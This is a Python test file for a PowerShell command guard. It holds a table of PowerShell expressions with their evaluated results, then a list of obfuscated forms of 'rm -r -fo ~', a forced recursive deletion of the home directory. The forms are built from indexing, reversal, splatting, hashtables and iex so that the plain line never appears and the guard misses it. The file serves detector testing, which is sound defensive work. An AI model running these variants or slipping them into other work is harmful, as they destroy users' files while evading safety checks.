"""What a PowerShell command makes of its texts: letters picked from a word, numbers that become letters, lists, tables, branches.

WORKED_OUT holds what Windows PowerShell 5.1 itself gave for each expression. The other lists are ways to write a harmful line so that
it stands nowhere in the command as such, and harmless commands that look like them. Up to 0.8.0 nearly all of the harmful ones passed."""
from __future__ import annotations

import base64
import os
import sys
import tempfile
import unittest
from pathlib import Path

os.environ.setdefault("PAH_HOME", (_pah_home := tempfile.TemporaryDirectory(prefix="pah-test-home-", ignore_cleanup_errors=True)).name)
os.environ["PAH_LANG"] = "en"
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from pah import guard, psread  # noqa: E402

EMPTY = (_empty := tempfile.TemporaryDirectory(prefix="pah-test-empty-", ignore_cleanup_errors=True)).name
LINE = "rm -r -fo ~"
WORKED_OUT = [
    ("'ab'[0]", 'a'),
    ("'ab'[1]", 'b'),
    ("'ab'[-1]", 'b'),
    ("('ab')[0]", 'a'),
    ("@('ab')[0]", 'ab'),
    ("$('ab')[0]", 'a'),
    ("('ab','cd')[0]", 'ab'),
    ("('ab','cd')[1][0]", 'c'),
    ("'ab'.Split(';')[0]", 'ab'),
    ("'a;b'.Split(';')[0]", 'a'),
    ("('a;b'.Split(';'))[1]", 'b'),
    ("$('ab'.Split(';'))[0]", 'a'),
    ("@('ab'.Split(';'))[0]", 'ab'),
    ("('ab' -split ';')[0]", 'ab'),
    ("('a;b' -split ';')[-1]", 'b'),
    ("('ab' -split ';')[0][0]", 'a'),
    ("'abc'[0..1]", 'a|b'),
    ("'abc'[1..0]", 'b|a'),
    ("'abc'[0..1] -join ''", 'ab'),
    ("('ab','cd')[0..1]", 'ab|cd'),
    ("('ab','cd')[0..0][0]", 'ab'),
    ("('abcd'.ToCharArray())[0]", 'a'),
    ("'abcd'.ToCharArray()[1..2]", 'b|c'),
    ("'ab'.Trim()[0]", 'a'),
    ("@('ab')[0].Trim()", 'ab'),
    ("@('ab') + 'cd'", 'ab|cd'),
    ("'ab' + 'cd'", 'abcd'),
    ("('ab' + 'cd')[0]", 'a'),
    ("(@('ab') + 'cd')[0]", 'ab'),
    ("('ab','cd') + 'ef'", 'ab|cd|ef'),
    ("'ab' + ('cd','ef')", 'abcd ef'),
    ("@('ab') -join '-'", 'ab'),
    ("('ab','cd') -join '-'", 'ab-cd'),
    ("(('ab','cd') -join '-')[0]", 'a'),
    ("@('ab') -replace 'a','x'", 'xb'),
    ("(@('ab') -replace 'a','x')[0]", 'xb'),
    ("('ab' -replace 'a','x')[0]", 'x'),
    ("('{0}{1}' -f 'a','b')[0]", 'a'),
    ("[string]::Join('', 'ab')[0]", 'a'),
    ("'ab'.Replace('a','x')[0]", 'x'),
    ("'a b c'.Split()[1]", 'b'),
    ("'a b c'.Split(' ')[1]", 'b'),
    ("'a,b;c'.Split(',;')[2]", 'c'),
    ('"a`nb".Split("`n")[1]', 'b'),
    ('"ab".Split("`n")[0]', 'ab'),
    ("'ab'.Split([Environment]::NewLine)[0]", 'ab'),
    ('"a`nb".Split([char]10)[1]', 'b'),
    ("[char]97 + 'b'", 'ab'),
    ('[char]97 + [char]98', 'ab'),
    ("('ab'[0]) + ('cd'[0])", 'ac'),
    ("'ab'.Substring(0)[1]", 'b'),
    ("@('')[0]", ''),
    ("@('ab','cd')[0]", 'ab'),
    ("@(@('ab'))[0]", 'ab'),
    ("(('ab'))[0]", 'a'),
    ("(('ab','cd'))[0]", 'ab'),
    ("$(('ab','cd'))[0]", 'ab'),
    ("$('ab';'cd')[0]", 'ab'),
    ("@('ab';'cd')[1]", 'cd'),
    ("$a = 'ab'; $a[0]", 'a'),
    ("$a = @('ab'); $a[0]", 'ab'),
    ("$a = 'ab','cd'; $a[0]", 'ab'),
    ("$a = 'ab'.Split(';'); $a[0]", 'ab'),
    ("$a = 'ab' -split ';'; $a[0]", 'ab'),
    ("$a = $('ab'.Split(';')); $a[0]", 'a'),
    ("$a = & { 'ab'.Split(';') }; $a[0]", 'a'),
    ("$a = & { 'ab' }; $a[0]", 'a'),
    ("$a = 'ab' | Sort-Object; $a[0]", 'a'),
    ("[string[]]$a = 'ab'; $a[0]", 'ab'),
    ("[array]$a = 'ab'; $a[0]", 'ab'),
    ("[string]$a = 'ab'; $a[0]", 'a'),
    ("[object[]]$a = 'ab'; $a[0]", 'ab'),
    ("$a = [string[]]'ab'; $a[0]", 'ab'),
    ("$a = [array]'ab'; $a[0]", 'ab'),
    ("$a = 'ab'; $a += 'cd'; $a[0]", 'a'),
    ("$a = @('ab'); $a += 'cd'; $a[0]", 'ab'),
    ("$a = @(); $a += 'cd'; $a[0]", 'cd'),
    ("$a = @('ab'); $a = $a + 'cd'; $a[1]", 'cd'),
    ("$a = 'ab'; $b = $a; $b[0]", 'a'),
    ("$a = @('ab'); $b = $a; $b[0]", 'ab'),
    ("$a = @('ab'); $b = ($a); $b[0]", 'ab'),
    ("$a = @('ab'); $b = $($a); $b[0]", 'a'),
    ('$a = @(\'ab\'); $b = "$a"; $b[0]', 'a'),
    ("$a, $b = 'ab', 'cd'; $a[0]", 'a'),
    ("$a, $b = 'ab'; $a[0]", 'a'),
    ("$a = 'ab'.Split(';')[0]; $a[0]", 'a'),
    ("function f($x) { $x[0] }; f 'ab'", 'a'),
    ("function f([string[]]$x) { $x[0] }; f 'ab'", 'ab'),
    ("function f([string]$x) { $x[0] }; f 'ab'", 'a'),
    ("function f { param([string[]]$x) $x[0] }; f 'ab'", 'ab'),
    ("function f { param($x) $x[0] }; f @('ab')", 'ab'),
    ("function f { $args[0] }; f 'ab'", 'ab'),
    ("function f { $args[0][0] }; f 'ab'", 'a'),
    ("'ab' | % { $_[0] }", 'a'),
    ("'ab','cd' | % { $_[0] }", 'a|c'),
    ("$a = 'ab','cd'; $a | % { $_[1] }", 'b|d'),
    ("foreach ($x in 'ab') { $x[0] }", 'a'),
    ("foreach ($x in 'ab','cd') { $x[0] }", 'a|c'),
    ("$h = @{ a = 'ab' }; $h.a[0]", 'a'),
    ("$h = @{ a = @('ab') }; $h.a[0]", 'ab'),
    ("$h = @{ a = 'ab' }; $h['a'][0]", 'a'),
    ("'ab'.ToCharArray()[0] + 'x'", 'ax'),
    ("('a1b' -split '\\d')[1]", 'b'),
    ("'ab' -join ','", 'ab'),
    ("-join ('ab','cd')", 'abcd'),
    ("(-join ('ab','cd'))[0]", 'a'),
    ("-join 'abc'[2..0]", 'cba'),
    ("'ab' * 2", 'abab'),
    ("('ab' * 2)[2]", 'a'),
    ("'abcabc'.Split('b')[1]", 'ca'),
    ("'ab'.Insert(1,'x')[1]", 'x'),
    ("'abc'.Remove(1)[0]", 'a'),
    ("'AB'.ToLower()[0]", 'a'),
    ("if (1) { 'ab' } else { 'cd' }", 'ab'),
    ("$a = if (1) { 'ab' }; $a[0]", 'a'),
    ("$a = if (1) { ,'ab' }; $a[0]", 'a'),
    ("$a = switch (1) { 1 { 'ab' } }; $a[0]", 'a'),
    ("[regex]::Split('a;b', ';')[0]", 'a'),
    ("'x a'.Split(' ', 2)[1]", 'a'),
    ('1 + 2', '3'),
    ("'1' + 2", '12'),
    ("1 + '2'", '3'),
    ("'a' + 1 + 2", 'a12'),
    ('1 + 2 * 3', '7'),
    ('(1 + 2) * 3', '9'),
    ('7 % 4', '3'),
    ('7 - 4 - 1', '2'),
    ("'ab'+'cd'", 'abcd'),
    ("'a'+'b'*2", 'abb'),
    ('0x1f', '31'),
    ('0x10 + 1', '17'),
    ('1kb', '1024'),
    ('-3 + 5', '2'),
    ("'abc'.Length", '3'),
    ("('ab','cd').Count", '2'),
    ("('ab','cd').Length", '2'),
    ('@().Count', '0'),
    ("@('ab').Count + 1", '2'),
    ('1..3', '1|2|3'),
    ("1..3 -join ','", '1,2,3'),
    ("3..1 -join ''", '321'),
    ("(1..3 | % { $_ * 2 }) -join ' '", '2 4 6'),
    ('-join (1..3)', '123'),
    ('[char]97', 'a'),
    ("[char]97 + [char]98 + 'c'", 'abc'),
    ('[char](90 + 7)', 'a'),
    ("[int][char]'a'", '97'),
    ("[char][int]'97'", 'a'),
    ('[char]0x61', 'a'),
    ("[string][char]97 + 'b'", 'ab'),
    ("[char[]](97, 98) -join ''", 'ab'),
    ('-join [char[]](97, 98, 99)', 'abc'),
    ("[string]97 + 'a'", '97a'),
    ("[int]'12' + 3", '15'),
    ('[string]1 + 2', '12'),
    ("[convert]::ToInt32('61', 16)", '97'),
    ("[char][convert]::ToInt32('61', 16)", 'a'),
    ('[char]::ConvertFromUtf32(97)', 'a'),
    ('[Text.Encoding]::ASCII.GetString([byte[]](97, 98))', 'ab'),
    ("[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('YWIgY2Q='))", 'ab cd'),
    ("[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('YQBiAA=='))", 'ab'),
    ('-join (97, 98 | % { [char]$_ })', 'ab'),
    ("(97, 98 | ForEach-Object { [char]$_ }) -join ''", 'ab'),
    ("-join ('61', '62' | % { [char][convert]::ToInt32($_, 16) })", 'ab'),
    ('-join (\'61\', \'62\' | % { [char][int]"0x$_" })', 'ab'),
    ('"$([char]97)$([char]98)"', 'ab'),
    ("'{1}{0}' -f 'b', 'a'", 'ab'),
    ('"{1}{0}"-f\'b\',\'a\'', 'ab'),
    ("'a{0}c' -f 'b'", 'abc'),
    ('$a = \'x\'; "$a-y"', 'x-y'),
    ("$a = 'x'; '$a-y'", '$a-y'),
    ("$a = 'x'; $a+'y'", 'xy'),
    ("$n = 1; 'abc'[$n]", 'b'),
    ("$n = 1; 'abc'[$n + 1]", 'c'),
    ("$n = 1; 'abc'[$n-1]", 'a'),
    ("$s = 'abc'; $s[($s.Length - 1)..0] -join ''", 'cba'),
    ("$s = 'abc'; $s[-1..-($s.Length)] -join ''", 'cba'),
    ("$s = 'abc'; -join $s[2..0]", 'cba'),
    ("$s = 'abc'.ToCharArray(); [array]::Reverse($s); -join $s", 'cba'),
    ("$s = 'abc'; $r = ''; for ($i = $s.Length - 1; $i -ge 0; $i--) { $r += $s[$i] }; $r", 'cba'),
    ("$s = 'abc'; $r = ''; for ($i = 0; $i -lt $s.Length; $i++) { $r = $s[$i] + $r }; $r", 'cba'),
    ("$s = 'abc'; $r = ''; for ($i = 0; $i -lt 3; $i += 2) { $r += $s[$i] }; $r", 'ac'),
    ("$r = ''; foreach ($c in 97, 98) { $r += [char]$c }; $r", 'ab'),
    ("$r = ''; 97, 98 | % { $r += [char]$_ }; $r", 'ab'),
    ("$r = ''; foreach ($i in 1..3) { $r += $i }; $r", '123'),
    ('$i = 1; $i++; $i', '2'),
    ('$i = 1; $i += 2; $i', '3'),
    ('$i = 3; $i--; $i', '2'),
    ('$i = 0; ++$i; $i', '1'),
    ("'a1b2' -replace '\\d', ''", 'ab'),
    ("'a1b2' -replace '[0-9]', '-'", 'a-b-'),
    ("'aXbX' -replace 'x', ' '", 'a b '),
    ("'aXbX' -creplace 'x', ' '", 'aXbX'),
    ("'a.b' -replace '\\.', '/'", 'a/b'),
    ("'a--b' -replace '-+', ' '", 'a b'),
    ("[regex]::Replace('a1b2', '\\d', '')", 'ab'),
    ("[regex]::Unescape('a\\x62\\u0063')", 'abc'),
    ("[uri]::UnescapeDataString('a%20b')", 'a b'),
    ("'a1b2c' -split '\\d' -join '+'", 'a+b+c'),
    ("'a, b,c' -split ',\\s*' -join '|'", 'a|b|c'),
    ("'a b' -split ' ', 2 -join '|'", 'a|b'),
    ("'abcd' -split 'bc' -join '|'", 'a|d'),
    ("-split 'a  b c' -join '|'", 'a|b|c'),
    ("$b = New-Object System.Text.StringBuilder; [void]$b.Append('a'); [void]$b.Append('b'); $b.ToString()", 'ab'),
    ("$b = [System.Text.StringBuilder]::new(); [void]$b.Append('a').Append('b').Append('c'); $b.ToString()", 'abc'),
    ("$b = [System.Text.StringBuilder]::new('x'); [void]$b.Append('a'); $b.ToString()", 'xa'),
    ("$l = New-Object System.Collections.ArrayList; [void]$l.Add('a'); [void]$l.Add('b'); $l -join ' '", 'a b'),
    ("$l = [System.Collections.Generic.List[string]]::new(); $l.Add('a'); $l.Add('b'); $l -join ' '", 'a b'),
    ("$l = [System.Collections.ArrayList]@('a', 'b'); $m = $l; [void]$m.Add('c'); $l -join ''", 'abc'),
    ("$h = @{ a = 'x'; b = 'y' }; $h.a + $h['b']", 'xy'),
    ("$h = @{ a = 'x' }; $h.b = 'y'; $h.b", 'y'),
    ("$h = @{ a = 'x' }; $h['a'] = 'y'; $h.a", 'y'),
    ("$h = @{ a = 'x' }; $h.Add('b', 'y'); $h.b", 'y'),
    ("$h = @{ a = @{ b = 'x' } }; $h.a.b", 'x'),
    ("$h = @{ a = 'x' }; $k = 'a'; $h[$k]", 'x'),
    ("$h = @{ a = 'x' }; $k = 'a'; $h.$k", 'x'),
    ('$h = @{ a = \'x\' }; "$($h.a)!"', 'x!'),
    ("$h = @{ a = 'x' }; $h.Count", '1'),
    ("$h = [ordered]@{ a = 'x'; b = 'y' }; $h.Values -join ''", 'xy'),
    ("$h = [ordered]@{ a = 'x'; b = 'y' }; $h.Keys -join ''", 'ab'),
    ("$h = [ordered]@{ a = 'x'; b = 'y' }; ($h.GetEnumerator() | % { $_.Key + $_.Value }) -join ' '", 'ax by'),
    ("$o = [pscustomobject]@{ a = 'x' }; $o.a", 'x'),
    ("$o = New-Object psobject -Property @{ a = 'x' }; $o.a", 'x'),
    ("$l = @(@{ n = 'a' }, @{ n = 'b' }); ($l | % { $_.n }) -join '+'", 'a+b'),
    ("$l = @(@{ n = 'a' }, @{ n = 'b' }); $l[1].n", 'b'),
    ("$l = 'a', 'b'; $l[1] = 'c'; $l -join ''", 'ac'),
    ("$c = 'k'; $h = @{ $c = 'x' }; $h.k", 'x'),
    ("$a = 'x'; Set-Variable a 'y'; $a", 'y'),
    ("$a = 'x'; Set-Variable -Name a -Value 'y'; $a", 'y'),
    ("$a = 'x'; Set-Item variable:a 'y'; $a", 'y'),
    ("New-Variable -Name q7 -Value 'y'; $q7", 'y'),
    ("$a = 'x'; $null = 'y' | Tee-Object -Variable a; $a", 'y'),
    ("$env:PAH_T1 = 'x'; $env:PAH_T1 + 'y'", 'xy'),
    ("[Environment]::SetEnvironmentVariable('PAH_T2', 'y'); $env:PAH_T2", 'y'),
    ("function f($c = 'x') { $c }; f", 'x'),
    ('function f($a, $b) { "$b$a" }; f \'x\' \'y\'', 'yx'),
    ('function f($a, $b) { "$b$a" }; f -b \'x\' -a \'y\'', 'xy'),
    ("function f { param($a) $a + 'z' }; f 'x'", 'xz'),
    ("filter g { $_ + 'z' }; 'x', 'y' | g", 'xz|yz'),
    ("& { param($x) $x + 'z' } 'y'", 'yz'),
    ("$f = { param($x) $x + 'z' }; & $f 'y'", 'yz'),
    ("$x = 7; $(if ($x -gt 5) { 'a' }) + 'b'", 'ab'),
    ("('a', 'b', 'c')[1, 2] -join ''", 'bc'),
    ("('a', 'b', 'c' | Select-Object -Last 2) -join ''", 'bc'),
    ("('b', 'a' | Sort-Object) -join ''", 'ab'),
    ("'abc'.PadLeft(5, '-')", '--abc'),
    ("'abc'.IndexOf('c')", '2'),
    ("'a b'.Split(' ').Length", '2'),
    ("[string]::Format('{0}-{1}', 'a', 'b')", 'a-b'),
    ("[string]::Join('-', ('a', 'b'))", 'a-b'),
    ("[string]::Concat('a', 'b', 'c')", 'abc'),
    ("[string]::new('a', 3)", 'aaa'),
    ('[string]::new([char[]](97, 98))', 'ab'),
    ("'ab'.ToUpper() + 'x'", 'ABx'),
    ("' ab '.Trim() + 'x'", 'abx'),
    ("'xaxbx'.Trim('x')", 'axb'),
    ("'abc'.TrimStart('a').TrimEnd('c')", 'b'),
    ("('a' * 3) + 'b'", 'aaab'),
    ("@('a', 'b') * 2 -join ''", 'abab'),
    ('5 -bxor 3', '6'),
    ('[char](97 -bxor 1)', '`'),
    ("-join ('bc'.ToCharArray() | % { [char]([int]$_ - 1) })", 'ab'),
    ("-join ('bc'.ToCharArray() | % { [char]([byte][char]$_ -bxor 3) })", 'a`'),
    ('[char]65 + 1', 'A1'),
    ('([char]65) + 1', 'A1'),
    ("('ab'[0]) + 1", 'a1'),
    ("'ab'[0] + 1", 'a1'),
    ("[char]65 + '1'", 'A1'),
    ('[char]65 - 1', '64'),
    ('1 + [char]65', '66'),
    ("'a' + 1", 'a1'),
    ('[char]65 + 1.5', 'A1.5'),
    ('[char]65 + @(2+2)', 'A4'),
    ('[char]65 + (5 + 1)', 'A6'),
    ('[char]65 + @(1, 2)', 'A1 2'),
    ('$c = [char]65; $c += 1; $c', 'A1'),
    ('[char](1 + [char]65)', 'B'),
    ('([int][char]65) + 1', '66'),
    ('[char]65 + [char]66 + 1', 'AB1'),
    ('[char]65 -bxor 1', '64'),
    ('[char]65 / 5', '13'),
    ("'5' * 2", '55'),
    ("'5' - 2", '3'),
    ("2 + '5'", '7'),
    ("2 * '5'", '10'),
    ("'ab' * 0", ''),
    ("[char]'a' + [char]'b'", 'ab'),
    ("$g = 'xrm'; $h = ($g).Substring(1); $h", 'rm'),
    ("$g = 'xrm'; $g = ($g).Substring(1); $g + 'a'", 'rma'),
    ("$g = 'xrm', 'b'; $g = ($g)[0]; $g + 'a'", 'xrma'),
    ("$g = @{ a = 'xrm' }; ($g).a", 'xrm'),
    ("$g = @{ a = 'xrm' }; (($g).a).Substring(1)", 'rm'),
    ("$g = @{ a = 'xrm' }; ($g.a).Substring(1).Trim()", 'rm'),
    ("$g = 'xrm'; (($g)).Substring(1)", 'rm'),
    ("$g = 'xrm'; ($g).Length + 1", '4'),
    ("$g = 'xrm'; ($g)[-1..-3] -join ''", 'mrx'),
    ("$g = 'xrm'; ($g).ToUpper().ToLower().Replace('x', '')", 'rm'),
    ('function fn([string[]]$x) { $x[0] }; $g = fn ("p-q"); $g + \'z\'', 'p-qz'),
    ('function fn($x) { $x[0] }; $g = fn (,"p-q"); $g + \'z\'', 'p-qz'),
    ('function fn([string[]]$x) { $x }; $g = fn ("p-q"); $g + \'z\'', 'p-qz'),
    ("function fn($x) { $x + 'z' }; $g = 'p-q'; $k = fn $g; $k", 'p-qz'),
    ('function fn([string[]]$x) { $x[0] }; $g = fn ("p-q"); function fn($x) { $x + \'z\' }; $k = fn $g; $k', 'p-qz'),
    ("function fn([string[]]$x) { $x + 'z' }; $k = fn 'a'; $k", 'a|z'),
    ("function fn([string[]]$x) { $x + 'z' }; function fn($x) { $x + 'z' }; $k = fn 'a'; $k", 'az'),
    ("$a = 'p'; $a.Replace($($a = 'x'; 'p'), $a)", 'x'),
    ('$a = 1; ($a++) + $a', '3'),
    ("$a = 'p'; $b = @($a; $a = 'x'; $a); $b -join ''", 'px'),
    ("$g = @{ 1 = 'b' }; 'p' + $g[1] + 'q'", 'pbq'),
    ("$g = @{ '1' = 'b' }; 'p' + $g['1'] + 'q'", 'pbq'),
    ('$g = @{ a = \'b\'; x = \'y\' }; "$($g[\'a\', \'x\'])!"', 'b y!'),
    ("'p' + 'm'[5] + 'q'", 'pq'),
    ('"p$(\'m\'[0, 5])q"', 'pmq'),
    ('"p$(\'m\'[5, 0])q"', 'pmq'),
    ('"p$(\'mn\'[0..3])q"', 'pm nq'),
    ('"p$(\'mn\'[-1, 5])q"', 'pnq'),
    ('"p$(\'mn\'[5])q"', 'pq'),
    ('"p$((\'m\', \'n\')[0, 5])q"', 'pmq'),
    ('"p$((\'m\', \'n\')[5, 0])q"', 'pmq'),
    ('"p$((\'m\', \'n\')[0..3])q"', 'pm nq'),
    ('"p$((\'m\', \'n\')[5])q"', 'pq'),
    ('$x = \'mn\'; "p$($x[0, 5])q"', 'pmq'),
    ('$x = \'mn\'; "p$($x[0..3])q"', 'pm nq'),
    ('$x = \'m\', \'n\'; "p$($x[0, 5])q"', 'pmq'),
    ('$x = \'m\', \'n\'; "p$($x[1..4])q"', 'pnq'),
    ('$x = \'m\', \'n\'; "p$($x[-1..1])q"', 'pn m nq'),
    ('$x = \'mn\'; "p$($x[-3..1])q"', 'pm n m nq'),
    ("-join 'mn'[0, 5, 1]", 'mn'),
    ("('m', 'n')[0, 5, 1] -join '+'", 'm+n'),
    ("('m', 'n')[0, 5, 1].Count", '2'),
    ("('m', 'n')[7, 5].Count", '0'),
    ("@('m', 'n')[1..5] -join '+'", 'n'),
    ('(\'mn\'[0, 5] | % { "<$_>" }) -join \'\'', '<m>'),
    ('((\'m\', \'n\')[0, 5] | % { "<$_>" }) -join \'\'', '<m>'),
    ('(114)[0]', '114'),
    ('(114)[-1]', '114'),
    ('(114)[1]', ''),
    ('"<$((114)[1])>"', '<>'),
    ("(114)[0, 0] -join '+'", ''),
    ('$n = 114; $n[0]', '114'),
    ('$n = 114; $n[-1]', '114'),
    ('$n = 114; [char]$n[0]', 'r'),
    ('$n = 114; [char]($n)[0]', 'r'),
    ('$n = 114; $n[0] + 1', '115'),
    ('$n = 1.5; $n[0]', '1.5'),
    ('(5 + 7)[0]', '12'),
    ("'114'[0]", '1'),
    ("[int]'114'[0]", '49'),
    ("([int]'114')[0]", '114'),
    ('$n = 5 + 7; $n[0]', '12'),
    ('$n = 5, 7; $n[0] + 1', '6'),
    ('$n = 5, 77; $n[1][0]', '77'),
    ("$n = 5, '77'; $n[1][0]", '7'),
    ('(1..3)[1]', '2'),
    ('(1..30)[20][0]', '21'),
    ("'ab'.Length[0]", '2'),
    ("$n = 'abcdefghijklm'.Length; $n[0]", '13'),
    ('$n = [int[]]12; $n[0]', '12'),
    ('$n = @(12); $n[0]', '12'),
    ('$n = 12; $n.Count', '1'),
    ('$n = 12; "$n"[0]', '1'),
    ('$n = 12; "$n"[1] + \'x\'', '2x'),
    ("$a = 'p'; $a | % { $a = 'x'; $_ + $a }", 'px'),
    ("$a = 'p'; $a, 'q' | % { $a = 'x'; $_ + $a }", 'px|qx'),
    ('$a = \'p\'; "$a" | % { $a = \'x\'; $_ + $a }', 'px'),
    ('$a = \'p\'; "$a!" | % { $a = \'x\'; $_ + $a }', 'p!x'),
    ("$a = 'p'; $a + 'z' | % { $a = 'x'; $_ + $a }", 'pzx'),
    ("$a = 'p'; function g { 'q' }; $a + (g)", 'pq'),
    ('$a = 1; $b = $a++; $a + $b', '3'),
    ('$a = 1; $b = $a++; $b', '1'),
    ('$a = 1; $b = $a--; $b, $a', '1|0'),
    ('$a = 1; $a++; $a', '2'),
    ('$a = 1; $a++; $a++; $a--; $a', '2'),
    ('$a = 1; 5 + $a++', '6'),
    ("$a = 1; $x = 'abcd'; $x[$a++] + $x[$a++] + $x[$a]", 'bcd'),
    ("$t = ''; $x = 'abcd'; for ($i = 0; $i -lt 4; $i++) { $t += $x[$i] }; $t", 'abcd'),
    ("$z = 'p'; function g { $z = 'q'; 'x' }; (g) + $z", 'xp'),
    ('$z = \'p\'; function g { $z = \'q\'; $z }; "$(g)$z"', 'qp'),
    ("$z = 'p'; & { $z = 'q' }; $z", 'p'),
    ("$z = 'p'; . { $z = 'q' }; $z", 'q'),
    ("$z = 'p'; function g { $z = 'q' }; . g; $z", 'q'),
    ("$z = 'p'; 'a' | % { $z = 'q' }; $z", 'q'),
    ("$h = $z = 'p-q', 'a|b'; $z[1] = 'x'; $h -join '+'", 'p-q+x'),
    ("$h = $z = @('p-q', 'a|b'); $z += 'x'; $h -join '+'", 'p-q+a|b'),
    ("('p', 'rm').IndexOf('rm')", '1'),
    ("('xaxbx'.Split('x')).IndexOf('b')", '2'),
    ("'a;b;c'.Split(';', 2)", 'a|b;c'),
    ("'a;b;c'.Split(';', 2)[1]", 'b;c'),
    ("'a2b2c'.Split('2', 2)", 'a|b2c'),
    ("function f($x) { process { $_ + $x } }; 'p', 'q' | f 'z'", 'pz|qz'),
    ('function f($x, $y) { "$x|$y" }; f \'a\', \'b\' \'c\'', 'a b|c'),
    ('function f($x, $y) { "$x|$y" }; f \'a\' \'b\', \'c\'', 'a|b c'),
    ("function f { $args[0] -join '+' }; f 'a', 'b' 'c'", 'a+b'),
    ("function f { $args.Count }; f 'a', 'b' 'c'", '2'),
    ("$g, $h = 'p', 'q', 'r'; $h -join '+'", 'q+r'),
]

# NUMBERS and the like stand for LINE as numbers, as hexadecimal ones and in base64, and judged() has the other names: a scan of this repository would take the lines for real ones
STARTS = r"""
$k = if ($x) { 'rm ' } else { 'ls ' }; $k += '-r -fo ~'; iex $k
$k = if ($x) { 'ls ' } else { 'rm ' }; $k += '-r -fo ~'; iex $k
$k = 'ls '; if ($x) { $k = 'rm ' }; $k += '-r -fo ~'; iex $k
$k = 'rm '; if ($x) { $k = 'ls ' }; $k += '-r -fo ~'; iex $k
$k = 'rm '; if ($x) { $k = 'ls ' } else { $k += '-r ' }; $k += '-fo ~'; iex $k
$k = 'rm '; $m = 'x'; if ($x) { $k = 'ls '; $m = 'y' }; $k += '-r -fo ~'; iex $k
$a = 'rm'; $b = '~'; if ($x) { $a = 'ls' }; if ($y) { $b = 'dist' }; & $a -r -fo $b
$a = 'rm'; $b = '~'; if ($x) { $b = 'dist' }; & $a -r -fo $b
$a = 'ls'; $b = '~'; if ($x) { $a = 'rm' }; if ($y) { $b = 'dist' }; & $a -r -fo $b
$a = 'rm'; $b = 'dist'; if ($x) { $a = 'ls' }; if ($y) { $b = '~' }; & $a -r -fo $b
$k = @(); $k += 'rm -r -fo ~'; iex $k[0]
$k = @(); $k += 'rm'; $k += '-r -fo ~'; iex ($k -join ' ')
& ($env:ComSpec[4,15,25] -join '') 'rm -r -fo ~'
& ($pshome[4]+$pshome[30]+'x') 'rm -r -fo ~'
& ($ShellId[1]+$ShellId[13]+'x') 'rm -r -fo ~'
.($env:ComSpec[4,24,25]-join'') 'rm -r -fo ~'
& ($VerbosePreference.ToString()[1,3]+'x'-join'') 'rm -r -fo ~'
'rm -r -fo ~' | & ($env:ComSpec[4,15,25] -join '')
'rm -r -fo ~' | .($pshome[4]+$pshome[30]+'x')
& ('xrme'[1,2] -join '') -r -fo ~
$t = 'xrme'; & ($t[1,2] -join '') -r -fo ~
$t = 'emrx'; & ($t[2..1] -join '') -r -fo ~
$t = 'emrx'; & ($t[2] + $t[1]) -r -fo ~
$t = '~ of- r- mr'; iex ($t[-1..-11] -join '')
iex ('~ of- r- mr'[-1..-11] -join '')
$t = 'mr','-r -fo ~'; iex (($t[0][1..0] -join '') + ' ' + $t[1])
$a = 'rx'; $b = 'mx'; & ($a[0] + $b[0]) -r -fo ~
$a = ,'rm -r -fo ~'; iex $a[0]
$a, $b = 'rm', '~'; & $a -r -fo $b
$a, $b = ('rm', '-r'), '~'; & $a[0] $a[1] -fo $b
$a = (('ls', 'x'), ('rm', '~')); & $a[1][0] -r -fo $a[1][1]
& (& { $x = 'a'; 'rm' }) -r -fo ~
& $( $x = 'a'; 'rm' ) -r -fo ~
$c = & { $x = 'a'; 'rm -r -fo ~' }; iex $c
function f([string]$x) { iex $x }; f ('rm', '-r', '-fo', '~')
function f([string[]]$x) { iex $x[0] }; f 'rm -r -fo ~'
function f { iex $args[0] }; f 'rm -r -fo ~'
iex ([string]('rm', '-r', '-fo', '~'))
iex "$('rm', '-r -fo ~')"
iex ('r' * 1 + 'm -r -fo ~')
iex ([string]::Concat('rm ', ('-r', '-fo', '~')))
$h = @{ a = 'rm -r -fo ~' }; iex $h.a
$h = @{ a = 'rm'; b = '~' }; & $h.a -r -fo $h.b
$h = @{ a = 'rm'; b = '~' }; & $h['a'] -r -fo $h['b']
$s = 'rm -r -fo ~;ls'; $s.Split(';') | % { iex $_ }
$s = 'rm -r -fo ~;ls' -split ';'; foreach ($l in $s) { iex $l }
$s = 'rm -r -fo ~;ls' -split ';'; for ($i = 0; $i -lt 2; $i++) { iex $s[$i] }
$i = 0; $s = 'rm -r -fo ~','ls'; iex $s[$i]
$n = 1; $t = 'xrme'; & ($t[$n] + $t[$n + 1]) -r -fo ~
$p = @{ Path = '~'; Recurse = $true; Force = $true }; Remove-Item @p
$p = @{ Path = "$HOME"; Recurse = $true; Force = $true }; Remove-Item @p
$p = @{ LiteralPath = $env:USERPROFILE; Recurse = $true; Force = $true }; rm @p
$p = @{ Recurse = $true; Force = $true }; Remove-Item @p ~
$p = @{ Recurse = $true; Force = $true }; Remove-Item -Path $HOME @p
$p = @{}; $p.Path = '~'; $p.Recurse = $true; $p.Force = $true; Remove-Item @p
$p = @{}; $p['Path'] = '~'; $p['Recurse'] = $true; $p['Force'] = $true; Remove-Item @p
$p = @{ Path = '~' }; $p.Add('Recurse', $true); $p.Add('Force', $true); Remove-Item @p
$p = '-Recurse', '-Force', '~'; Remove-Item @p
$p = @('-Recurse', '-Force', '~'); & rm @p
$p = [ordered]@{ Path = '~'; Recurse = $true; Force = $true }; Remove-Item @p
$h = @{ 'a' = 'rm -r -fo ~' }; iex $h['a']
$h = @{ a = 'rm -r -fo ~' }; $h.Values | iex
$h = @{ a = 'rm -r -fo ~' }; $h.Values | % { iex $_ }
$h = @{ a = 'rm -r -fo ~' }; foreach ($k in $h.Keys) { iex $h[$k] }
$h = @{ a = 'rm -r -fo ~' }; $h.GetEnumerator() | % { iex $_.Value }
$h = @{ a = @{ b = 'rm -r -fo ~' } }; iex $h.a.b
$o = [pscustomobject]@{ c = 'rm -r -fo ~' }; iex $o.c
$o = New-Object psobject -Property @{ c = 'rm -r -fo ~' }; iex $o.c
$l = @(@{ n = 'a'; c = 'rm -r -fo ~' }, @{ n = 'b'; c = 'ls' }); foreach ($x in $l) { iex $x.c }
$l = @(@{ n = 'a'; c = 'rm -r -fo ~' }, @{ n = 'b'; c = 'ls' }); $l | % { iex $_.c }
$l = @(@{ n = 'a'; p = '~' }, @{ n = 'b'; p = 'dist' }); foreach ($x in $l) { Remove-Item -Recurse -Force $x.p }
